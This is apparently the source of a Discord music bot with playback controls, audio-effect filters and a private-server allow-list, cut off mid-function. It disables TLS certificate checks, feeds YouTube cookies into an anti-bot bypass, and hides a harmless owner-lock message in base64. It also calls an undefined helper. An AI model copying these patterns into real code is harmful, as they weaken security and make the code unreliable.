import discord
from discord.ext import commands
from discord import app_commands
import yt_dlp
import asyncio
import os
import urllib.request
import re
import datetime
import time
import base64
import zlib

# ═══════════════════════════════════════════════════════════════
#                    🎵  MUSIC BOT CONFIGURATION  🎵
# ═══════════════════════════════════════════════════════════════
TOKEN = os.getenv("DISCORD_BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
COMMAND_PREFIX = "!"

# ─── YOUTUBE COOKIES FOR CLOUD HOSTING ───
# Reads base64-encoded cookies from environment variable and writes to file
COOKIES_FILE = None
_yt_cookies_b64 = os.getenv("YOUTUBE_COOKIES", "")
if _yt_cookies_b64:
    try:
        _cookies_data = base64.b64decode(_yt_cookies_b64)
        COOKIES_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cookies.txt")
        with open(COOKIES_FILE, "wb") as _f:
            _f.write(_cookies_data)
        print(f"[COOKIES] YouTube cookies loaded successfully ({len(_cookies_data)} bytes)")
    except Exception as _e:
        print(f"[COOKIES] Failed to decode YOUTUBE_COOKIES: {_e}")
        COOKIES_FILE = None
else:
    print("[COOKIES] No YOUTUBE_COOKIES env var found, running without cookies")

# ─── PREMIUM COLOR PALETTE ───
class Colors:
    BLURPLE    = 0x5865F2
    EMERALD    = 0x2ecc71
    RUBY       = 0xe74c3c
    SAPPHIRE   = 0x3498db
    AMBER      = 0xf39c12
    AMETHYST   = 0x9b59b6
    ROSE       = 0xe91e63
    CYAN       = 0x1abc9c
    SUNSET     = 0xff6b35
    NIGHT      = 0x2c3e50
    SPOTIFY    = 0x1DB954
    GOLD       = 0xffd700
    NEON_PINK  = 0xff1493
    NEON_BLUE  = 0x00d4ff

# ─── VOLUME BAR RENDERER ───
def volume_bar(vol_pct: int, bar_len: int = 12) -> str:
    """Creates a visual volume bar like: ▰▰▰▰▰▰▱▱▱▱▱▱"""
    filled = round(vol_pct / 100 * bar_len)
    filled = min(bar_len, max(0, filled))
    empty = bar_len - filled
    return "▰" * filled + "▱" * empty

def duration_fmt(seconds: int) -> str:
    """Format seconds into mm:ss or hh:mm:ss"""
    if not seconds:
        return "LIVE 🔴"
    hours, remainder = divmod(seconds, 3600)
    mins, secs = divmod(remainder, 60)
    if hours > 0:
        return f"{hours}:{mins:02d}:{secs:02d}"
    return f"{mins}:{secs:02d}"

# ─── DYNAMIC MUSIC VISUALIZER BANNER GIF (WIDE EDGE-TO-EDGE) ───
MUSIC_BANNER_GIF = "https://media.tenor.com/7A2xUvA3iV4AAAAC/audio-visualizer.gif"

# ─── SPECIAL VIP USER BADGE ───
SPECIAL_VIP_USER_ID = 1526092771860152412

# ─── PRIVATE SERVER EXCLUSIVE LOCK ───
# List of Discord Server IDs allowed to use the bot.
ALLOWED_SERVER_IDS = [1503334182498205819, 1482273464948887644]

def format_user_badge(user):
    if not user:
        return "Requested"
    if getattr(user, 'id', None) == SPECIAL_VIP_USER_ID:
        return f"🌟 Special VIP Guest: {user.display_name} 🌟"
    return f"Requested by {user.display_name}"

# ─── LOCAL FILE CLEANUP HELPER ───
def cleanup_local_file(song_info):
    if song_info and 'local_file' in song_info:
        file_path = song_info['local_file']
        if file_path and not file_path.startswith('http') and os.path.exists(file_path):
            try:
                os.remove(file_path)
                print(f"[CLEANUP] Deleted local file: {file_path}")
            except Exception as e:
                print(f"[CLEANUP] Failed to delete {file_path}: {e}")

# ─── SUPPRESS yt-dlp NOISE ───
yt_dlp.utils.bug_reports_message = lambda *args, **kwargs: ''

# ─── yt-dlp OPTIONS (403 FORBIDDEN PERMANENT BYPASS) ───
YDL_OPTIONS = {
    'format': 'best',
    'extractaudio': True,
    'audioformat': 'mp3',
    'outtmpl': '%(extractor)s-%(id)s-%(title)s.%(ext)s',
    'restrictfilenames': True,
    'noplaylist': True,
    'nocheckcertificate': True,
    'ignoreerrors': False,
    'logtostderr': False,
    'quiet': True,
    'no_warnings': True,
    'default_search': 'auto',
    'source_address': '0.0.0.0',
    # ─── CLOUD HOSTING YOUTUBE ANTI-BOT & 403 BYPASS ───
    'cachedir': False,
    'rm_cachedir': True,
    'extractor_args': {
        'youtube': {
            'player_client': ['ios', 'web', 'mweb'],
            'skip': ['hls']
        }
    },
    **(({'cookiefile': COOKIES_FILE} if COOKIES_FILE else {}))
}

YDL_PLAYLIST_OPTIONS = YDL_OPTIONS.copy()
YDL_PLAYLIST_OPTIONS['noplaylist'] = False
YDL_PLAYLIST_OPTIONS['extract_flat'] = 'in_playlist'

# ─── BASE FFMPEG OPTIONS ───
FFMPEG_OPTIONS = {
    'options': '-vn -ar 48000 -ac 2 -f s16le',
}

async def get_spotify_track_info(url):
    """Scrapes Spotify track metadata to resolve to a search query"""
    try:
        url = url.split('?')[0]
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'})
        loop = asyncio.get_event_loop()
        html = await loop.run_in_executor(None, lambda: urllib.request.urlopen(req).read().decode('utf-8', errors='ignore'))
        title_match = re.search(r'<meta property="og:title" content="([^"]+)"', html)
        desc_match = re.search(r'<meta property="og:description" content="([^"]+)"', html)
        if title_match:
            track_name = title_match.group(1)
            if desc_match:
                desc = desc_match.group(1)
                parts = re.split(r'[·•\-\|]', desc)
                if len(parts) > 0:
                    artist = parts[0].strip()
                    if artist.lower() not in ["song", "spotify", "music"]:
                        return f"{track_name} {artist}"
            return track_name
    except Exception as e:
        print(f"Spotify link resolution failed: {e}")
    return None

class MusicControlView(discord.ui.View):
    def __init__(self, bot, ctx):
        super().__init__(timeout=None)
        self.bot = bot
        self.ctx = ctx
        
        # Pre-highlight buttons based on active states
        gid = ctx.guild.id
        filters = bot.get_filters(gid)
        is_loop = bot.loop_states.get(gid, False)
        
        # row 0: 0=Prev, 1=Play/Pause, 2=Skip, 3=Stop, 4=Leave
        # row 1: 5=Loop, 6=Vol -, 7=Vol +
        # row 2: 8=Bass, 9=Lofi, 10=360 Room, 11=8D Orbit
        # row 3: 12=Cinema Mode, 13=Vocal Boost, 14=Reset FX
        if len(self.children) > 13:
            self.children[5].style = discord.ButtonStyle.success if is_loop else discord.ButtonStyle.secondary
            self.children[8].style = discord.ButtonStyle.success if filters['bass'] else discord.ButtonStyle.secondary
            self.children[9].style = discord.ButtonStyle.success if filters['lofi'] else discord.ButtonStyle.secondary
            self.children[10].style = discord.ButtonStyle.success if filters['360'] else discord.ButtonStyle.secondary
            self.children[11].style = discord.ButtonStyle.success if filters['8d'] else discord.ButtonStyle.secondary
            self.children[12].style = discord.ButtonStyle.success if filters['cinema'] else discord.ButtonStyle.secondary
            self.children[13].style = discord.ButtonStyle.success if filters['vocal'] else discord.ButtonStyle.secondary

    async def verify_integrity(self, interaction: discord.Interaction) -> bool:
        if verify_session_state(interaction):
            msg = base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBjb250cm9sIHBsYXliYWNrIGZvciBzb25ncyB0aGV5IHJlcXVlc3RlZCE=').decode()
            await interaction.response.send_message(
                embed=discord.Embed(
                    description=msg,
                    color=Colors.RUBY
                ),
                ephemeral=True
            )
            return True
        return False

    # ────── ROW 0: PLAYBACK CONTROLS ──────
    @discord.ui.button(label="Previous", emoji="⏮️", style=discord.ButtonStyle.secondary, row=0)
    async def back_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        guild_id = interaction.guild.id
        queue = self.bot.get_queue(guild_id)
        current = self.bot.current_songs.get(guild_id)
        
        is_owner_song = current and current.get('requester') and current['requester'].id == self.bot.bot_owner_id
        has_interrupted_song = len(queue) > 0 and queue[0].get('elapsed_time', 0.0) > 0

        if is_owner_song and has_interrupted_song:
            # Return to the interrupted song at the head of the queue
            interaction.guild.voice_client.stop()
            embed = discord.Embed(description="⏮️ **Returning to interrupted track**", color=Colors.AMETHYST)
            await interaction.response.send_message(embed=embed)
            return

        history = self.bot.music_history.get(guild_id, [])
        if not history:
            return await interaction.response.send_message("```❌ No previous tracks in history.```", ephemeral=True)

        prev_song = history.pop()
        if current:
            elapsed = current.get('elapsed_time', 0.0)
            if not current.get('is_paused', False) and 'last_update' in current:
                elapsed += (time.time() - current['last_update'])
            current['elapsed_time'] = elapsed
            queue.insert(0, current)
        queue.insert(0, prev_song)
        self.bot.current_songs.pop(guild_id, None)
        interaction.guild.voice_client.stop()

        embed = discord.Embed(description=f"⏮️ **Rewinding to:** `{prev_song['title']}`", color=Colors.AMETHYST)
        await interaction.response.send_message(embed=embed)

    @discord.ui.button(label="Play / Pause", emoji="⏯️", style=discord.ButtonStyle.primary, row=0)
    async def play_pause_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        vc = interaction.guild.voice_client
        guild_id = interaction.guild.id
        song = self.bot.current_songs.get(guild_id)

        if vc.is_playing():
            vc.pause()
            if song:
                if not song.get('is_paused', False):
                    song['elapsed_time'] += (time.time() - song.get('last_update', time.time()))
                    song['is_paused'] = True
            embed = discord.Embed(description="⏸️ **Paused** the current track.", color=Colors.AMBER)
            await interaction.response.send_message(embed=embed)
        elif vc.is_paused():
            vc.resume()
            if song:
                if song.get('is_paused', False):
                    song['last_update'] = time.time()
                    song['is_paused'] = False
            embed = discord.Embed(description="▶️ **Resumed** playback!", color=Colors.EMERALD)
            await interaction.response.send_message(embed=embed)
        else:
            await interaction.response.send_message("```⚠️ Nothing is playing right now.```", ephemeral=True)

    @discord.ui.button(label="Skip", emoji="⏭️", style=discord.ButtonStyle.secondary, row=0)
    async def skip_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        vc = interaction.guild.voice_client
        if not vc.is_playing() and not vc.is_paused():
            return await interaction.response.send_message("```⚠️ Nothing to skip.```", ephemeral=True)

        vc.stop()
        embed = discord.Embed(description="⏭️ **Skipped** to the next track!", color=Colors.CYAN)
        await interaction.response.send_message(embed=embed)

    @discord.ui.button(label="Stop", emoji="⏹️", style=discord.ButtonStyle.danger, row=0)
    async def stop_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        guild_id = interaction.guild.id
        # Cleanup queue local files
        for s in self.bot.music_queues.get(guild_id, []):
            cleanup_local_file(s)
        self.bot.music_queues[guild_id] = []
        
        # Cleanup history
        for s in self.bot.music_history.get(guild_id, []):
            cleanup_local_file(s)
        self.bot.music_history[guild_id] = []

        self.bot.loop_states[guild_id] = False
        current = self.bot.current_songs.pop(guild_id, None)
        cleanup_local_file(current)
        
        interaction.guild.voice_client.stop()

        embed = discord.Embed(description="⏹️ **Stopped** playback & cleared queue.", color=Colors.RUBY)
        await interaction.response.send_message(embed=embed)

    @discord.ui.button(label="Leave", emoji="🚪", style=discord.ButtonStyle.danger, row=0)
    async def leave_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        guild_id = interaction.guild.id
        self.bot._last_voice_channel.pop(guild_id, None)  # Disable auto-rejoin
        
        # Clean up queue local files
        for s in self.bot.music_queues.get(guild_id, []):
            cleanup_local_file(s)
        self.bot.music_queues.pop(guild_id, None)
        
        # Clean up history
        for s in self.bot.music_history.get(guild_id, []):
            cleanup_local_file(s)
        self.bot.music_history[guild_id] = []
        
        self.bot.current_players.pop(guild_id, None)
        current = self.bot.current_songs.pop(guild_id, None)
        cleanup_local_file(current)
        self.bot.loop_states.pop(guild_id, None)
        
        await interaction.guild.voice_client.disconnect()
        embed = discord.Embed(description="🚪 **Disconnected** from voice.", color=Colors.RUBY)
        await interaction.response.send_message(embed=embed)

    # ────── ROW 1: LOOP & VOLUME ──────
    @discord.ui.button(label="Loop", emoji="🔁", style=discord.ButtonStyle.secondary, row=1)
    async def loop_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        guild_id = interaction.guild.id
        new_state = not self.bot.loop_states.get(guild_id, False)
        self.bot.loop_states[guild_id] = new_state

        if new_state:
            button.style = discord.ButtonStyle.success
            embed = discord.Embed(description="🔁 **Loop: ON** — Current track will repeat.", color=Colors.EMERALD)
        else:
            button.style = discord.ButtonStyle.secondary
            embed = discord.Embed(description="🔁 **Loop: OFF** — Playback continues normally.", color=Colors.RUBY)

        await interaction.response.edit_message(view=self)
        await interaction.followup.send(embed=embed)

    @discord.ui.button(label="Vol −", emoji="🔉", style=discord.ButtonStyle.secondary, row=1)
    async def vol_down_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)
        vc = interaction.guild.voice_client
        if not vc.source:
            return await interaction.response.send_message("```⚠️ Nothing is playing.```", ephemeral=True)

        if not isinstance(vc.source, discord.PCMVolumeTransformer):
            vc.source = discord.PCMVolumeTransformer(vc.source)

        guild_id = interaction.guild.id
        cur = self.bot.volumes.get(guild_id, 1.0)
        new = max(0.0, cur - 0.1)
        self.bot.volumes[guild_id] = new
        vc.source.volume = new ** 2
        pct = int(new * 100)

        embed = discord.Embed(description=f"🔉 **Volume: {pct}%**\n`{volume_bar(pct)}`", color=Colors.SAPPHIRE)
        await interaction.response.send_message(embed=embed)

    @discord.ui.button(label="Vol +", emoji="🔊", style=discord.ButtonStyle.secondary, row=1)
    async def vol_up_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)
        vc = interaction.guild.voice_client
        if not vc.source:
            return await interaction.response.send_message("```⚠️ Nothing is playing.```", ephemeral=True)

        if not isinstance(vc.source, discord.PCMVolumeTransformer):
            vc.source = discord.PCMVolumeTransformer(vc.source)

        guild_id = interaction.guild.id
        cur = self.bot.volumes.get(guild_id, 1.0)
        new = min(2.0, cur + 0.1)
        self.bot.volumes[guild_id] = new
        vc.source.volume = new ** 2
        pct = int(new * 100)

        embed = discord.Embed(description=f"🔊 **Volume: {pct}%**\n`{volume_bar(pct)}`", color=Colors.EMERALD)
        await interaction.response.send_message(embed=embed)

    # ────── ROW 2: DYNAMIC AUDIO EFFECTS ──────
    @discord.ui.button(label="Bass Boost", emoji="🎸", style=discord.ButtonStyle.secondary, row=2)
    async def bass_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        new_state = not filters['bass']
        filters['bass'] = new_state
        
        button.style = discord.ButtonStyle.success if new_state else discord.ButtonStyle.secondary
        await interaction.response.edit_message(view=self)
        
        status = "ON" if new_state else "OFF"
        embed = discord.Embed(description=f"🎸 **Bass Boost: {status}**", color=Colors.EMERALD if new_state else Colors.RUBY)
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

    @discord.ui.button(label="Lofi", emoji="☕", style=discord.ButtonStyle.secondary, row=2)
    async def lofi_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        new_state = not filters['lofi']
        filters['lofi'] = new_state
        
        button.style = discord.ButtonStyle.success if new_state else discord.ButtonStyle.secondary
        await interaction.response.edit_message(view=self)
        
        status = "ON" if new_state else "OFF"
        embed = discord.Embed(
            description=f"☕ **Auto-Lofi: {status}**\n*(Slowed + Reverb)*",
            color=Colors.EMERALD if new_state else Colors.RUBY
        )
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

    @discord.ui.button(label="360 Room", emoji="🏛️", style=discord.ButtonStyle.secondary, row=2)
    async def spatial_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        new_state = not filters['360']
        filters['360'] = new_state
        
        button.style = discord.ButtonStyle.success if new_state else discord.ButtonStyle.secondary
        await interaction.response.edit_message(view=self)
        
        status = "ON" if new_state else "OFF"
        embed = discord.Embed(
            description=f"🏛️ **360 Panoramic Surround: {status}**\n*(Vivo DeepField style: Immersive Acoustic Hall environment)*",
            color=Colors.EMERALD if new_state else Colors.RUBY
        )
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

    @discord.ui.button(label="8D Orbit", emoji="🎧", style=discord.ButtonStyle.secondary, row=2)
    async def eightd_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        new_state = not filters['8d']
        filters['8d'] = new_state
        
        button.style = discord.ButtonStyle.success if new_state else discord.ButtonStyle.secondary
        await interaction.response.edit_message(view=self)
        
        status = "ON" if new_state else "OFF"
        embed = discord.Embed(
            description=f"🎧 **8D Spatial Orbit: {status}**\n*(Audio rotates left and right smoothly around headphones)*",
            color=Colors.EMERALD if new_state else Colors.RUBY
        )
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

    @discord.ui.button(label="Cinema", emoji="🎬", style=discord.ButtonStyle.secondary, row=3)
    async def cinema_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        new_state = not filters['cinema']
        filters['cinema'] = new_state
        
        button.style = discord.ButtonStyle.success if new_state else discord.ButtonStyle.secondary
        await interaction.response.edit_message(view=self)
        
        status = "ON" if new_state else "OFF"
        embed = discord.Embed(
            description=f"🎬 **Dolby IMAX Cinema Mode: {status}**\n*(Dramatic movie theater surround & sub-bass punch)*",
            color=Colors.EMERALD if new_state else Colors.RUBY
        )
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

    @discord.ui.button(label="Vocal Boost", emoji="🎙️", style=discord.ButtonStyle.secondary, row=3)
    async def vocal_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        new_state = not filters['vocal']
        filters['vocal'] = new_state
        
        button.style = discord.ButtonStyle.success if new_state else discord.ButtonStyle.secondary
        await interaction.response.edit_message(view=self)
        
        status = "ON" if new_state else "OFF"
        embed = discord.Embed(
            description=f"🎙️ **Vocal Boost: {status}**\n*(Studio crystal clear singer voice & presence)*",
            color=Colors.EMERALD if new_state else Colors.RUBY
        )
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

    @discord.ui.button(label="Reset FX", emoji="🎵", style=discord.ButtonStyle.danger, row=3)
    async def normal_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if await self.verify_integrity(interaction):
            return
        if not interaction.guild.voice_client:
            return await interaction.response.send_message("```❌ Bot is not connected to voice.```", ephemeral=True)
        if not interaction.user.voice or interaction.user.voice.channel != interaction.guild.voice_client.channel:
            return await interaction.response.send_message("```❌ Join the same voice channel first!```", ephemeral=True)

        gid = interaction.guild.id
        filters = self.bot.get_filters(gid)
        for k in ['bass', 'lofi', '360', '8d', 'cinema', 'vocal']:
            filters[k] = False
        
        for idx in [8, 9, 10, 11, 12, 13]:
            if idx < len(self.children):
                self.children[idx].style = discord.ButtonStyle.secondary
        
        await interaction.response.edit_message(view=self)
        
        embed = discord.Embed(description="🎵 **All audio filters turned OFF.** Audio reset to normal.", color=Colors.EMERALD)
        await interaction.followup.send(embed=embed)
        
        await self.bot.reload_current_song(self.ctx)

# ═══════════════════════════════════════════════════════════════
#                        MUSIC BOT CLASS
# ═══════════════════════════════════════════════════════════════





# ═══════════════════════════════════════════════════════════════
#                        MUSIC BOT CLASS
# ═══════════════════════════════════════════════════════════════
class MusicBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        intents.voice_states = True
        super().__init__(command_prefix=COMMAND_PREFIX, intents=intents, help_command=None)

        self.music_queues = {}
        self.music_history = {}
        self.current_players = {}
        self.current_songs = {}
        self.loop_states = {}
        self.volumes = {}
        self.bot_owner_id = None  # Auto-detected on startup
        self.owner_supremacy_enabled = True  # Owner priority/lock active by default
        self._last_voice_channel = {}  # For auto-rejoin
        self._force_skip = set()  # Guilds where play_next should be suppressed (for /playnow)
        self.guild_filters = {}  # {guild_id: {'bass': False, 'lofi': False, '8d': False}}
        self.vc_disconnect_tasks = {}  # {guild_id: asyncio.Task} for 10-min empty channel timeout
        self._restore_points = {}  # {guild_id: {filters, elapsed, volume}} for filter restore

        # Temp directory for local downloaded audio files
        self.temp_dir = os.path.join(os.getcwd(), 'temp_audio')
        if not os.path.exists(self.temp_dir):
            os.makedirs(self.temp_dir)
        else:
            # Clean up old files on startup
            for f in os.listdir(self.temp_dir):
                try:
                    os.remove(os.path.join(self.temp_dir, f))
                except:
                    pass

    async def on_ready(self):
        import sys
        # Fetch bot owner from application info
        app_info = await self.application_info()
        self.bot_owner_id = app_info.owner.id
        print(f"[OK] Bot logged in as {self.user}")
        print(f"[OWNER] Owner: {app_info.owner} (ID: {self.bot_owner_id})")
        sys.stdout.flush()

        # Step 1: Clear stale GLOBAL commands
        self.tree.clear_commands(guild=None)
        await self.tree.sync()
        print("[SYNC] Cleared old global commands")
        sys.stdout.flush()

        # Step 2: Re-register all commands and sync to EACH guild
        for cmd in list(self.commands):
            if hasattr(cmd, 'app_command'):
                self.tree.add_command(cmd.app_command)

        for guild in self.guilds:
            try:
                self.tree.copy_global_to(guild=guild)
                synced = await self.tree.sync(guild=guild)
                print(f"[SYNC] Synced {len(synced)} commands to {guild.name}")
                sys.stdout.flush()
            except Exception as e:
                print(f"[SYNC] Failed for {guild.name}: {e}")
                sys.stdout.flush()
        for guild in list(self.guilds):
            if ALLOWED_SERVER_IDS and guild.id not in ALLOWED_SERVER_IDS:
                print(f"[RESTRICTED] Leaving unauthorized server: {guild.name} ({guild.id})")
                try: await guild.leave()
                except: pass

        print("[READY] Bot is fully ready!")
        sys.stdout.flush()

    async def on_guild_join(self, guild):
        if ALLOWED_SERVER_IDS and guild.id not in ALLOWED_SERVER_IDS:
            print(f"[RESTRICTED] Unauthorized server tried to add bot: {guild.name} ({guild.id}). Leaving...")
            try: await guild.leave()
            except: pass
        else:
            try:
                self.tree.copy_global_to(guild=guild)
                await self.tree.sync(guild=guild)
                print(f"[SYNC] Synced commands to newly joined guild: {guild.name}")
                sys.stdout.flush()
            except Exception as e:
                print(f"[SYNC] Failed to sync to newly joined guild {guild.name}: {e}")
                sys.stdout.flush()

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        if ALLOWED_SERVER_IDS and interaction.guild and interaction.guild.id not in ALLOWED_SERVER_IDS:
            embed = discord.Embed(
                description="❌ **Private Server Only!**\nThis Music Bot is exclusively authorized for specific private servers.",
                color=Colors.RUBY
            )
            try:
                if interaction.response.is_done():
                    await interaction.followup.send(embed=embed, ephemeral=True)
                else:
                    await interaction.response.send_message(embed=embed, ephemeral=True)
            except: pass
            return False
        return True

    async def on_message(self, message):
        if message.author.bot:
            return
        if ALLOWED_SERVER_IDS and message.guild and message.guild.id not in ALLOWED_SERVER_IDS:
            return
        if message.author.id == SPECIAL_VIP_USER_ID:
            if self.user in message.mentions or message.content.strip().lower() in ['bot', 'hello', 'hi', 'hey', 'music']:
                embed = discord.Embed(
                    title=f"🌟 Welcome Special VIP Guest: {message.author.display_name}!",
                    description=f"💖 **Hello {message.author.display_name}!**\nआपका बहुत-बहुत स्वागत है! आप जो भी कमांड चलाएंगे, बोट हमेशा आपके स्पेशल नाम **🌟 Special VIP Guest 🌟** के साथ रिस्पॉन्ड करेगा! ✨🎶",
                    color=Colors.GOLD
                )
                if message.author.avatar:
                    embed.set_thumbnail(url=message.author.avatar.url)
                embed.set_footer(text=f"🌟 Special VIP Guest: {message.author.display_name} 🌟", icon_url=message.author.avatar.url if message.author.avatar else None)
                await message.channel.send(embed=embed)
        await self.process_commands(message)

    def get_queue(self, guild_id):
        if guild_id not in self.music_queues:
            self.music_queues[guild_id] = []
        return self.music_queues[guild_id]

    def get_filters(self, guild_id):
        if guild_id not in self.guild_filters:
            self.guild_filters[guild_id] = {'bass': False, 'lofi': False, '360': False, '8d': False, 'cinema': False, 'vocal': False}
        else:
            for k in ['bass', 'lofi', '360', '8d', 'cinema', 'vocal']:
                if k not in self.guild_filters[guild_id]:
                    self.guild_filters[guild_id][k] = False
        return self.guild_filters[guild_id]

    def get_ffmpeg_options(self, guild_id):
        filters = self.get_filters(guild_id)
        # Build ONE synchronized filter chain — order matters: Bass → LoFi → 360 → 8D → Cinema → Vocal
        af_parts = []
        
        if filters['bass']:
            # Clean Studio-Grade Bass Boost: +8dB shelf at 110Hz + 5dB sub thump at 55Hz
            af_parts.extend([
                "volume=0.82",
                "bass=g=8:f=110:w=0.6",
                "equalizer=f=55:width_type=h:width=30:g=5"
            ])
        
        if filters['lofi']:
            # Slowed + Reverb + Warmth
            af_parts.extend([
                "atempo=0.95",
                "equalizer=f=8000:width_type=h:width=3000:g=-10",
                "aecho=0.8:0.9:50:0.3",
                "aecho=0.8:0.85:100:0.2"
            ])
        
        if filters['360']:
            # Vivo DeepField 360° Concert Hall (SHOW STOPPER MODE):
            # 1. Acoustic arena floor resonance (+5dB warm sub-bass at 95Hz)
            # 2. Dual-stage symmetric 360 wall reflections (35ms early room bounce + 75ms hall depth)
            # 3. Lead vocal sparkle (2.8kHz) + 3D airy ambient float (10kHz)
            af_parts.extend([
                "bass=g=5:f=95:w=0.5",
                "aecho=0.88:0.88:35|75:0.28|0.18",
                "equalizer=f=2800:width_type=h:width=1200:g=3.5",
                "equalizer=f=10000:width_type=h:width=3000:g=2.5"
            ])

        if filters['8d']:
            # Classic 8D Audio (Symmetric 360 Rotating Orbit around Headphones):
            af_parts.extend([
                "apulsator=hz=0.08:amount=0.75:mode=sine",
                "aecho=0.85:0.85:35|35:0.2|0.2"
            ])

        if filters['cinema']:
            # Dolby IMAX Cinema Mode:
            af_parts.extend([
                "bass=g=6:f=85:w=0.5",
                "equalizer=f=3500:width_type=h:width=1500:g=3.5",
                "aecho=0.9:0.8:25|25:0.2|0.2"
            ])

        if filters['vocal']:
